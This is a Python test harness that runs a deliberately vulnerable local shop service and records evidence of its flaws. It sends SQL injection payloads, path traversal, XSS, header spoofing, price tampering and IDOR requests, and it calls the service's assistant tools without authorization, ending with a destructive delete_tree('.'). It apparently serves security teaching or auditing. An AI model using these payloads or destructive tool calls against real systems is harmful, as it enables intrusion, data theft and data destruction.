import json
import os
import sys
import threading
from http.server import ThreadingHTTPServer
from pathlib import Path
from urllib.error import HTTPError
from urllib.parse import quote
from urllib.request import Request, urlopen

from service import Shop, make_handler


def call(base, method, path, body=None, headers=None):
    headers = {"Content-Type": "application/json", **(headers or {})}
    data = json.dumps(body).encode() if body is not None else None
    request = Request(base + path, data=data, headers=headers, method=method)
    try:
        response = urlopen(request, timeout=5)
    except HTTPError as exc:
        response = exc
    with response:
        content = response.read()
        return response.status, dict(response.headers), content


def write(path, content):
    path.parent.mkdir(parents=True, exist_ok=True)
    if isinstance(content, (bytes, bytearray)):
        path.write_bytes(content)
    else:
        path.write_text(content, encoding="utf-8")


def to_serializable_response(resp):
    status, headers, body = resp
    headers_s = {str(k): str(v) for k, v in (headers or {}).items()}
    text = None
    try:
        text = body.decode("utf-8") if isinstance(body, (bytes, bytearray)) else str(body)
    except Exception:
        text = "<binary>"
    return {"status": status, "headers": headers_s, "body": text}


def main():
    base_dir = Path(__file__).resolve().parent.parent / "evidence" / "before"
    # Fresh server instance
    shop = Shop()
    server = ThreadingHTTPServer(("127.0.0.1", 0), make_handler(shop))
    server.daemon_threads = True
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    base = f"http://127.0.0.1:{server.server_port}"
    try:
        # 1) Login as alice and bob and staff
        status, _, body = call(base, "POST", "/login", {"username": "alice", "password": "learn-alice"})
        alice_token = json.loads(body.decode("utf-8"))['token'] if status == 200 else None
        status, _, body = call(base, "POST", "/login", {"username": "bob", "password": "learn-bob"})
        bob_token = json.loads(body.decode("utf-8"))['token'] if status == 200 else None
        status, _, body = call(base, "POST", "/login", {"username": "staff", "password": "learn-staff"})
        staff_token = json.loads(body.decode("utf-8"))['token'] if status == 200 else None
        write(base_dir / "auth" / "alice_token.json", json.dumps({"token": alice_token}, ensure_ascii=False))
        write(base_dir / "auth" / "bob_token.json", json.dumps({"token": bob_token}, ensure_ascii=False))
        write(base_dir / "auth" / "staff_token.json", json.dumps({"token": staff_token}, ensure_ascii=False))

        # 2) No-auth checks
        write(base_dir / "noauth" / "profile_id_1.json", json.dumps({
            "request": "/profile?id=1", "response": to_serializable_response(call(base, "GET", "/profile?id=1"))
        }, ensure_ascii=False))
        write(base_dir / "noauth" / "orders_get.json", json.dumps({
            "request": "/orders", "response": to_serializable_response(call(base, "GET", "/orders"))
        }, ensure_ascii=False))
        write(base_dir / "noauth" / "files_alice_receipt.json", json.dumps({
            "request": "/files?user=alice&path=receipt.txt", "response": to_serializable_response(call(base, "GET", "/files?user=alice&path=receipt.txt"))
        }, ensure_ascii=False))

        # 3) IDOR: alice accesses bob data
        write(base_dir / "idor" / "profile_bob_via_alice.json", json.dumps({
            "request": "/profile?id=2", "response": to_serializable_response(call(base, "GET", "/profile?id=2", headers={"X-Token": alice_token}))
        }, ensure_ascii=False))
        write(base_dir / "idor" / "files_bob_via_alice.json", json.dumps({
            "request": "/files?user=bob&path=receipt.txt", "response": to_serializable_response(call(base, "GET", "/files?user=bob&path=receipt.txt", headers={"X-Token": alice_token}))
        }, ensure_ascii=False))
        write(base_dir / "idor" / "assistant_context_order2_via_alice.json", json.dumps({
            "request": "/assistant/context?order_id=2", "response": to_serializable_response(call(base, "GET", "/assistant/context?order_id=2", headers={"X-Token": alice_token}))
        }, ensure_ascii=False))

        # 4) Role spoof: X-Role without staff session
        write(base_dir / "role_spoof" / "admin_export_with_header_only.json", json.dumps({
            "request": "/admin/export", "response": to_serializable_response(call(base, "GET", "/admin/export", headers={"X-Role": "staff"}))
        }, ensure_ascii=False))

        # 5) SQLi: profile/search/context
        prof_payload = "1 UNION SELECT 0, 'NAME', 'EMAIL', 'ADDR' -- "
        prof_path = f"/profile?id={quote(prof_payload, safe='')}"
        write(base_dir / "sqli" / "profile_union.json", json.dumps({
            "request": prof_path,
            "response": to_serializable_response(call(base, "GET", prof_path))
        }, ensure_ascii=False))
        write(base_dir / "sqli" / "search_like.json", json.dumps({
            "request": "/search?q=' OR 1=1 -- ",
            "response": to_serializable_response(call(base, "GET", "/search?q=%27%20OR%201%3D1%20--%20"))
        }, ensure_ascii=False))
        ac_payload = quote("1 OR 1=1", safe='')
        ac_path_str = f"/assistant/context?order_id={ac_payload}"
        write(base_dir / "sqli" / "assistant_context.json", json.dumps({
            "request": "/assistant/context?order_id=1", "response": to_serializable_response(call(base, "GET", "/assistant/context?order_id=1", headers={"X-Token": alice_token}))
        }, ensure_ascii=False))

        # 6) Price tampering
        write(base_dir / "price" / "order_lamp_low_price.json", json.dumps({
            "request": {"product": "lamp", "price": 1},
            "response": to_serializable_response(call(base, "POST", "/orders", {"product": "lamp", "price": 1}, headers={"X-Token": alice_token}))
        }, ensure_ascii=False))

        # 7) Files: read private note via path tricks
        write(base_dir / "files" / "private_note_via_alice.json", json.dumps({
            "request": "/files?user=alice&path=../../private/operator-note.txt",
            "response": to_serializable_response(call(base, "GET", "/files?user=alice&path=../../private/operator-note.txt", headers={"X-Token": alice_token}))
        }, ensure_ascii=False))

        # 8) HTML injection
        inj = "<b>hi</b><script>alert('x')</script>"
        call(base, "POST", "/reviews", {"product": "chair", "text": inj}, headers={"X-Token": alice_token})
        rv = call(base, "GET", "/reviews/view", headers={"X-Token": alice_token})
        write(base_dir / "xss" / "reviews_view.html", rv[2])

        # 9) Logs leakage
        call(base, "POST", "/login", {"username": "alice", "password": "learn-alice"})
        logs = call(base, "GET", "/debug/logs", headers={"X-Token": staff_token})
        write(base_dir / "logs" / "debug_logs.json", to_serializable_response(logs)["body"])  # logs are JSON body

        # 10) Assistant tools misuse (authorization checks)
        write(base_dir / "assistant" / "export_profiles_noauth.json", json.dumps({
            "request": {"decision": {"tool": "export_profiles"}},
            "response": to_serializable_response(call(base, "POST", "/assistant/execute", {"decision": {"tool": "export_profiles"}}))
        }, ensure_ascii=False))
        write(base_dir / "assistant" / "read_bob_receipt_via_alice.json", json.dumps({
            "request": {"decision": {"tool": "read_file", "arguments": {"path": "files/bob/receipt.txt"}}},
            "response": to_serializable_response(call(base, "POST", "/assistant/execute", {"decision": {"tool": "read_file", "arguments": {"path": "files/bob/receipt.txt"}}}, headers={"X-Token": alice_token}))
        }, ensure_ascii=False))

        # 11) Destructive: delete_tree(".") — last
        write(base_dir / "assistant" / "delete_tree_root.json", json.dumps({
            "request": {"decision": {"tool": "delete_tree", "arguments": {"path": "."}}},
            "response": to_serializable_response(call(base, "POST", "/assistant/execute", {"decision": {"tool": "delete_tree", "arguments": {"path": "."}}}, headers={"X-Token": alice_token}))
        }, ensure_ascii=False))

    finally:
        server.shutdown()
        thread.join(timeout=5)
        server.server_close()
        shop.close()


if __name__ == "__main__":
    main()
